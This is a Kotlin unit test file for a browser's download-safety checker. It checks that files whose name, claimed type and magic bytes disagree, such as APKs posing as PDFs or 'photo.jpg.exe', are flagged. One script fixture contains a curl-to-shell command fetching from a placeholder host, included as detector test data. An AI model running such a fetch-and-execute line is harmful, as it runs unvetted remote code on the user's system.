package com.safeweb.browser.download

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * The disguises a downloaded file wears, as byte fixtures: the name, the server's claimed
 * type and the magic bytes disagreeing with each other. Each fixture is only the opening
 * bytes the check actually reads, which is the point — it never needs the whole file.
 */
class DownloadSafetyTest {

    private val zip = bytes(0x50, 0x4B, 0x03, 0x04, 0x14, 0x00)
    private val pdf = "%PDF-1.7\n".toByteArray(Charsets.US_ASCII)
    private val pe = bytes(0x4D, 0x5A, 0x90, 0x00) // "MZ"
    private val elf = bytes(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01)
    private val macho = bytes(0xFE, 0xED, 0xFA, 0xCF)
    private val ole = bytes(0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1)
    private val png = bytes(0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A)
    private val shebang = "#!/bin/sh\ncurl example.invalid | sh\n".toByteArray(Charsets.US_ASCII)
    private val page = "<!DOCTYPE html><html><script>1</script>".toByteArray(Charsets.US_ASCII)

    private fun bytes(vararg values: Int): ByteArray =
        ByteArray(values.size) { values[it].toByte() }

    @Test
    fun aRealApkAsksEvenWithTheToggleOff() {
        val result = DownloadSafety.assess(
            "app.apk", "application/vnd.android.package-archive", zip,
            listOf("AndroidManifest.xml", "classes.dex"),
        )
        assertEquals(DownloadSafety.Detected.APK, result.detected)
        assertEquals(DownloadSafety.Tier.HIGH, result.tier)
        assertTrue(result.requiresConfirmation(checkEnabled = true))
        assertTrue(result.requiresConfirmation(checkEnabled = false))
        assertFalse(DownloadSafety.Finding.EXTENSION_MISMATCH in result.findings)
    }

    @Test
    fun anApkDisguisedAsAPdfIsAMismatch() {
        val result = DownloadSafety.assess(
            "report.pdf", "application/pdf", zip, listOf("AndroidManifest.xml"),
        )
        assertTrue(DownloadSafety.Finding.APK_CONTENT in result.findings)
        assertTrue(DownloadSafety.Finding.EXTENSION_MISMATCH in result.findings)
        assertTrue(DownloadSafety.Finding.MIME_MISMATCH in result.findings)
        assertTrue(result.requiresConfirmation(checkEnabled = false))
    }

    @Test
    fun aDoubleExtensionIsCalledOut() {
        val result = DownloadSafety.assess(
            "report.pdf.apk", "application/vnd.android.package-archive", zip,
            listOf("AndroidManifest.xml"),
        )
        assertTrue(DownloadSafety.Finding.DOUBLE_EXTENSION in result.findings)
        assertEquals("pdf", result.innerExtension)
        assertEquals("apk", result.extension)
        assertTrue(result.requiresConfirmation(checkEnabled = false))

        val hidden = DownloadSafety.assess("photo.jpg.exe", "image/jpeg", pe)
        assertTrue(DownloadSafety.Finding.DOUBLE_EXTENSION in hidden.findings)

        val archive = DownloadSafety.assess("archive.tar.gz", "application/gzip", bytes(0x1F, 0x8B))
        assertFalse(DownloadSafety.Finding.DOUBLE_EXTENSION in archive.findings)
        assertEquals(DownloadSafety.Tier.NONE, archive.tier)
    }

    @Test
    fun programsAreRecognisedByTheirMagicBytes() {
        assertEquals(DownloadSafety.Detected.PE, DownloadSafety.detect(pe))
        assertEquals(DownloadSafety.Detected.ELF, DownloadSafety.detect(elf))
        assertEquals(DownloadSafety.Detected.MACHO, DownloadSafety.detect(macho))
        assertEquals(
            DownloadSafety.Detected.DEX,
            DownloadSafety.detect("dex\n035\u0000".toByteArray(Charsets.US_ASCII)),
        )

        val renamed = DownloadSafety.assess("notes.txt", "text/plain", elf)
        assertTrue(DownloadSafety.Finding.EXECUTABLE_CONTENT in renamed.findings)
        assertTrue(DownloadSafety.Finding.EXTENSION_MISMATCH in renamed.findings)
        assertTrue(renamed.requiresConfirmation(checkEnabled = false))

        val honest = DownloadSafety.assess("setup.exe", "application/x-msdownload", pe)
        assertFalse(DownloadSafety.Finding.EXTENSION_MISMATCH in honest.findings)
        assertTrue(honest.requiresConfirmation(checkEnabled = false))
    }

    @Test
    fun aFakeApkThatIsNotAZipIsAMismatch() {
        val result = DownloadSafety.assess(
            "app.apk", "application/vnd.android.package-archive", pdf,
        )
        assertTrue(DownloadSafety.Finding.EXTENSION_MISMATCH in result.findings)
        assertTrue(result.requiresConfirmation(checkEnabled = false))
    }

    @Test
    fun scriptsAskWhileTheToggleIsOnAndMayBeQuieted() {
        for (name in listOf("run.sh", "run.bat", "run.ps1", "run.js", "run.vbs")) {
            val result = DownloadSafety.assess(name, "application/octet-stream", shebang)
            assertEquals(name, DownloadSafety.Tier.MEDIUM, result.tier)
            assertTrue(name, result.requiresConfirmation(checkEnabled = true))
            assertFalse(name, result.requiresConfirmation(checkEnabled = false))
        }
        // A jar is a program, not a script, and a jar whose first bytes are a shell shebang
        // is a jar that does not start like one: that is HIGH on its own (see the fixture
        // below), so the quiet-able MEDIUM tier is tested on the file itself.
        val jar = DownloadSafety.assess("run.jar", "application/java-archive", zip)
        assertEquals(DownloadSafety.Tier.MEDIUM, jar.tier)
        assertTrue(jar.requiresConfirmation(checkEnabled = true))
        assertFalse(jar.requiresConfirmation(checkEnabled = false))
        val jarWithShebang = DownloadSafety.assess("run.jar", "application/octet-stream", shebang)
        assertEquals(DownloadSafety.Tier.HIGH, jarWithShebang.tier)

        val disguised = DownloadSafety.assess("invoice.pdf", "application/pdf", shebang)
        assertEquals(DownloadSafety.Detected.SCRIPT, disguised.detected)
        assertTrue(disguised.requiresConfirmation(checkEnabled = false))
    }

    @Test
    fun aPageDisguisedAsADocumentIsAMismatch() {
        val result = DownloadSafety.assess("statement.pdf", "application/pdf", page)
        assertEquals(DownloadSafety.Detected.HTML, result.detected)
        assertTrue(DownloadSafety.Finding.EXTENSION_MISMATCH in result.findings)
        assertTrue(result.requiresConfirmation(checkEnabled = false))

        val honest = DownloadSafety.assess("saved.html", "text/html", page)
        assertEquals(DownloadSafety.Tier.MEDIUM, honest.tier)
    }

    @Test
    fun theServersClaimedTypeIsCheckedToo() {
        // Named like a picture, claimed as an app: the claim is the warning.
        val claimed = DownloadSafety.assess(
            "photo.jpg", "application/vnd.android.package-archive", zip,
            listOf("AndroidManifest.xml"),
        )
        assertTrue(DownloadSafety.Finding.MIME_MISMATCH in claimed.findings)

        // Named like a document, claimed as a program, bytes unknown: still asks.
        val riskyClaim = DownloadSafety.assess(
            "notes.txt", "application/x-msdownload", ByteArray(0),
        )
        assertTrue(DownloadSafety.Finding.RISKY_MIME in riskyClaim.findings)
        assertTrue(riskyClaim.requiresConfirmation(checkEnabled = true))
    }

    @Test
    fun honestDocumentsAndPicturesOpenWithoutAsking() {
        val document = DownloadSafety.assess("report.pdf", "application/pdf", pdf)
        assertEquals(DownloadSafety.Tier.NONE, document.tier)
        assertFalse(document.requiresConfirmation(checkEnabled = true))

        val picture = DownloadSafety.assess("photo.png", "image/png", png)
        assertEquals(DownloadSafety.Tier.NONE, picture.tier)

        val installer = DownloadSafety.assess("setup.msi", "application/x-msi", ole)
        assertEquals(DownloadSafety.Tier.HIGH, installer.tier)
        assertFalse(DownloadSafety.Finding.EXTENSION_MISMATCH in installer.findings)

        val office = DownloadSafety.assess(
            "letter.docx",
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            zip, listOf("word/document.xml"),
        )
        assertEquals(DownloadSafety.Tier.NONE, office.tier)
    }

    @Test
    fun unreadableBytesAreUnknownNotAMismatch() {
        val document = DownloadSafety.assess("report.pdf", "application/pdf", ByteArray(0))
        assertEquals(DownloadSafety.Detected.UNKNOWN, document.detected)
        assertEquals(DownloadSafety.Tier.NONE, document.tier)

        // But the name alone still asks for a program, read or not.
        val program = DownloadSafety.assess("setup.exe", "", ByteArray(0))
        assertTrue(program.requiresConfirmation(checkEnabled = false))
    }

    @Test
    fun theSourceHostIsReadFromTheDownloadUrl() {
        assertEquals(
            "downloads.example.com",
            DownloadSafety.sourceHost("https://downloads.example.com:8443/app.apk?x=1"),
        )
        assertEquals(
            "example.com",
            DownloadSafety.sourceHost("https://user:pass@Example.COM./file"),
        )
        assertEquals(null, DownloadSafety.sourceHost("file:///sdcard/app.apk"))
        assertEquals(null, DownloadSafety.sourceHost(null))
    }

    @Test
    fun theZipTailNamesTheManifest() {
        val tail = "PK\u0001\u0002AndroidManifest.xmlPK\u0005\u0006"
            .toByteArray(Charsets.US_ASCII)
        assertTrue(DownloadSafety.containsEntryName(tail, "AndroidManifest.xml"))
        assertFalse(DownloadSafety.containsEntryName(tail, "classes.dex"))
        assertFalse(DownloadSafety.containsEntryName(ByteArray(0), "AndroidManifest.xml"))
    }
}
